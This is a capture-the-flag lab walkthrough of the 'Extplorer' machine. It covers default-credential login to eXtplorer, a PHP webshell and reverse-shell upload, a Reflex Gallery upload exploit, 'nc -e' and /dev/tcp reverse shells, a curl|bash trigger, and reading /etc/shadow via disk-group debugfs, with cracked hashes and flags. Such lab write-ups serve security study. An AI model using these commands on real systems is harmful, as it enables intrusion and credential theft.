# Extplorer

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.16
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.41 ((Ubuntu)))
  - Additional webpages:
    - `http://192.168.207.16/readme.html`
    - `http://192.168.207.16/wordpress/`
    - `http://192.168.207.16/wp-includes/`
    - `http://192.168.207.16/filemanager/`

Browsed to `http://192.168.207.16`, which redirected to `http://192.168.207.16/wp-admin/setup-config.php` — an unconfigured WordPress setup page.

Enumerated the WordPress installation with `wpscan`:

```
wpscan --url http://192.168.207.16 -e u,ap -P /usr/share/wordlists/rockyou.txt --plugins-detection aggressive --force -t 100
...
[+] WordPress version 6.2 identified (Insecure, released on 2023-03-29).
 | Found By: Most Common Wp Includes Query Parameter In Homepage (Passive Detection)
 |  - http://192.168.207.16/wp-includes/css/dashicons.min.css?ver=6.2
 | Confirmed By:
 |  Common Wp Includes Query Parameter In Homepage (Passive Detection)
 |   - http://192.168.207.16/wp-includes/css/buttons.min.css?ver=6.2
 |  Style Etag (Aggressive Detection)
 |   - http://192.168.207.16/wp-admin/load-styles.php, Match: '6.2'
...
[+] Enumerating All Plugins (via Aggressive Methods)

[+] akismet
[+] https://github.com/placetopay/woocommerce-gateway-placetopay
...
[+] Enumerating Users (via Passive and Aggressive Methods)

[i] No Users Found.
```

Nothing interesting was found here.

Explored `http://192.168.207.16/filemanager/`, which was running **eXtplorer**.

Searched online for eXtplorer default credentials:

```
The default credentials for eXtplorer are admin / admin.
```

Logged in as `admin` at `http://192.168.207.16/filemanager/` using the credentials `admin:admin`.

Uploaded a PHP reverse shell through eXtplorer, browsed to it at `http://192.168.207.16/reverse_shell.php`, and caught the reverse shell with `penelope`:

```
www-data@dora:/$ whoami
www-data
```

Attempted to read the `local.txt` flag:

```
www-data@dora:/$ find / -name local.txt 2>/dev/null
/home/dora/local.txt
www-data@dora:/$ cat /home/dora/local.txt
cat: /home/dora/local.txt: Permission denied
```

Checked the permissions of `/home/dora/local.txt`:

```
www-data@dora:/$ ls -al /home/dora/local.txt
-r-------- 1 dora dora 33 Dec 17 13:02 /home/dora/local.txt
```

The flag was readable only by `dora`.

Uploaded `linpeas.sh` to the target. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@dora:/$ cd /tmp
www-data@dora:/tmp$ which wget
/usr/bin/wget

www-data@dora:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh`:

```
www-data@dora:/tmp$ chmod 777 linpeas.sh
www-data@dora:/tmp$ ./linpeas.sh
```

Important findings:

- Nothing interesting

Watched for hidden processes with `pspy64`:

```
www-data@dora:/tmp$ wget http://192.168.45.208:9001/linux/enum/pspy64

www-data@dora:/tmp$ chmod 777 pspy64
www-data@dora:/tmp$ ./pspy64
...
2026/12/17 06:43:01 CMD: UID=0     PID=47541  | /bin/bash /var/www/cleanup.sh
```

Nothing interesting was found here.

Explored `http://192.168.207.16/filemanager/` again:

- Noticed that upon login, an `Administration` panel pops up showing the `dora` user alongside `admin`
- Found `/filemanager/config/.htusers.php`:

```
<?php
    // ensure this file is being included by a parent file
    if( !defined( '_JEXEC' ) && !defined( '_VALID_MOS' ) ) die( 'Restricted access' );
    $GLOBALS["users"]=array(
    array('admin','21232f297a57a5a743894a0e4a801fc3','/var/www/html','http://localhost','1','','7',1),
    array('dora','$2a$08$zyiNvVoP/UuSMgO2rKDtLuox.vYj.3hZPVYq3i4oG3/CtgET7CjjS','/var/www/html','http://localhost','1','','0',1),
);
?>
```

This file contained the `dora` credentials.

Cracked `dora`'s password:

```
nano hash.txt
$2a$08$zyiNvVoP/UuSMgO2rKDtLuox.vYj.3hZPVYq3i4oG3/CtgET7CjjS

john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
...
doraemon         (?)
```

Found the credentials `dora:doraemon`.

Switched from `www-data` to `dora`:

```
www-data@dora:/tmp$ su dora
Password: doraemon
$ whoami
dora
```

Stabilised the shell with a reverse shell and caught it with `penelope`:

```
$ busybox nc 192.168.45.208 4444 -e bash

# penelope
dora@dora:/tmp$ whoami
dora
```

Retrieved the `local.txt` flag:

```
dora@dora:/tmp$ cd /home/dora
dora@dora:~$ cat local.txt
1a785af720199efe317a2b73b1ab83d1
```

### Alternative Initial Access — WordPress Reflex Gallery plugin file upload

Port 80 serves an unconfigured WordPress installation. The setup wizard can be completed by pointing it at a MariaDB instance running on the attacker machine, which creates an attacker-controlled administrator account. From the WordPress dashboard, the vulnerable Reflex Gallery plugin is installed, exposing an unauthenticated file uploader. A local HTML form uploads a PHP webshell into `wp-content/uploads`, which is then triggered over HTTP to execute a reverse shell as `www-data`.

```
docker run --detach --name some-mariadb -p 3306:3306 --env MARIADB_ROOT_PASSWORD=my-secret-pw mariadb:latest
```

```
<form method= "POST" action= "http://192.168.207.16/wp-content/plugins/reflex-gallery/admin/scripts/FileUploader/php.php?Year=2026&Month=01" enctype= "multipart/form-data" >
<input type= "file" name= "qqfile" ><br>
<input type= "submit" name= "Submit" value= "Pwn!" >
</form>
```

A PHP webshell is uploaded through the form, then served alongside a reverse shell script over HTTP and triggered:

```
<?php system($_REQUEST['cmd']);?>
```

```
sh -i >& /dev/tcp/192.168.45.208/53 0>&1
```

```
sudo python3 -m http.server 80
```

```
http://192.168.207.16/wp-content/uploads/2026/01/shell13.php?cmd=curl%20192.168.45.208/shell.sh|bash
```

Credit: [Guilherme Alves — OffSec Proving Grounds Extplorer Writeup](https://blog.hackersonsteroids.org/posts/offsec-pg-extplorer)

## Privilege escalation

Ran `linpeas.sh` for privilege escalation enumeration:

```
dora@dora:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
╔══════════╣ My user (T1033)
uid=1000(dora) gid=1000(dora) groups=1000(dora),6(disk)
```

The `dora` user was a member of the `disk` group, which grants raw access to block devices and effectively bypasses filesystem permissions. Exploited this group membership (per [HackTricks](https://hacktricks.wiki/en/linux-hardening/user-information/interesting-groups-linux-pe/index.html#disk-group)) by first checking the disk space summary to identify the partition where the root directory is mounted:

```
dora@dora:/tmp$ df -h
Filesystem                         Size  Used Avail Use% Mounted on
/dev/mapper/ubuntu--vg-ubuntu--lv  9.8G  5.1G  4.2G  55% /
udev                               947M     0  947M   0% /dev
tmpfs                              992M     0  992M   0% /dev/shm
tmpfs                              199M  1.2M  198M   1% /run
tmpfs                              5.0M     0  5.0M   0% /run/lock
tmpfs                              992M     0  992M   0% /sys/fs/cgroup
/dev/loop0                          62M   62M     0 100% /snap/core20/1611
/dev/loop4                          68M   68M     0 100% /snap/lxd/22753
/dev/loop2                          50M   50M     0 100% /snap/snapd/18596
/dev/loop3                          92M   92M     0 100% /snap/lxd/24061
/dev/loop1                          64M   64M     0 100% /snap/core20/1852
/dev/sda2                          1.7G  209M  1.4G  13% /boot
tmpfs                              199M     0  199M   0% /run/user/1000
```

The root directory was mounted on `/dev/mapper/ubuntu--vg-ubuntu--lv`. Used `debugfs` to interact with the raw block device, first attempting to read the SSH private key of the root user:

```
dora@dora:/tmp$ debugfs /dev/mapper/ubuntu--vg-ubuntu--lv
debugfs 1.45.5 (07-Jan-2020)
debugfs:  cat /root/.ssh/id_rsa
/root/.ssh/id_rsa: File not found by ext2_lookup
```

The key was not present, so read `/etc/shadow` from the same `debugfs` session:

```
debugfs:  cat /etc/shadow
root:$6$AIWcIr8PEVxEWgv1$3mFpTQAc9Kzp4BGUQ2sPYYFE/dygqhDiv2Yw.XcU.Q8n1YO05.a/4.D/x4ojQAkPnv/v7Qrw7Ici7.hs0sZiC.:19453:0:99999:7:::
daemon:*:19235:0:99999:7:::
bin:*:19235:0:99999:7:::
sys:*:19235:0:99999:7:::
sync:*:19235:0:99999:7:::
games:*:19235:0:99999:7:::
man:*:19235:0:99999:7:::
lp:*:19235:0:99999:7:::
mail:*:19235:0:99999:7:::
news:*:19235:0:99999:7:::
uucp:*:19235:0:99999:7:::
proxy:*:19235:0:99999:7:::
www-data:*:19235:0:99999:7:::
backup:*:19235:0:99999:7:::
list:*:19235:0:99999:7:::
irc:*:19235:0:99999:7:::
gnats:*:19235:0:99999:7:::
nobody:*:19235:0:99999:7:::
systemd-network:*:19235:0:99999:7:::
systemd-resolve:*:19235:0:99999:7:::
systemd-timesync:*:19235:0:99999:7:::
messagebus:*:19235:0:99999:7:::
syslog:*:19235:0:99999:7:::
_apt:*:19235:0:99999:7:::
tss:*:19235:0:99999:7:::
uuidd:*:19235:0:99999:7:::
tcpdump:*:19235:0:99999:7:::
landscape:*:19235:0:99999:7:::
pollinate:*:19235:0:99999:7:::
usbmux:*:19381:0:99999:7:::
sshd:*:19381:0:99999:7:::
systemd-coredump:!!:19381::::::
lxd:!:19381::::::
fwupd-refresh:*:19381:0:99999:7:::
dora:$6$PkzB/mtNayFM5eVp$b6LU19HBQaOqbTehc6/LEk8DC2NegpqftuDDAvOK20c6yf3dFo0esC0vOoNWHqvzF0aEb3jxk39sQ/S4vGoGm/:19453:0:99999:7:::
```

This revealed the `root` password hash.

Cracked `root`'s password:

```
nano hash.txt
$6$AIWcIr8PEVxEWgv1$3mFpTQAc9Kzp4BGUQ2sPYYFE/dygqhDiv2Yw.XcU.Q8n1YO05.a/4.D/x4ojQAkPnv/v7Qrw7Ici7.hs0sZiC.

john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
...
explorer         (?)
```

Found the credentials `root:explorer`.

Switched from `dora` to `root`:

```
dora@dora:/tmp$ su root
Password: explorer
root@dora:/tmp# whoami
root
```

Retrieved the `proof.txt` flag:

```
root@dora:/tmp# cd /root
root@dora:~# cat proof.txt
73c23423f6fc7127da31120e06d1972f
```
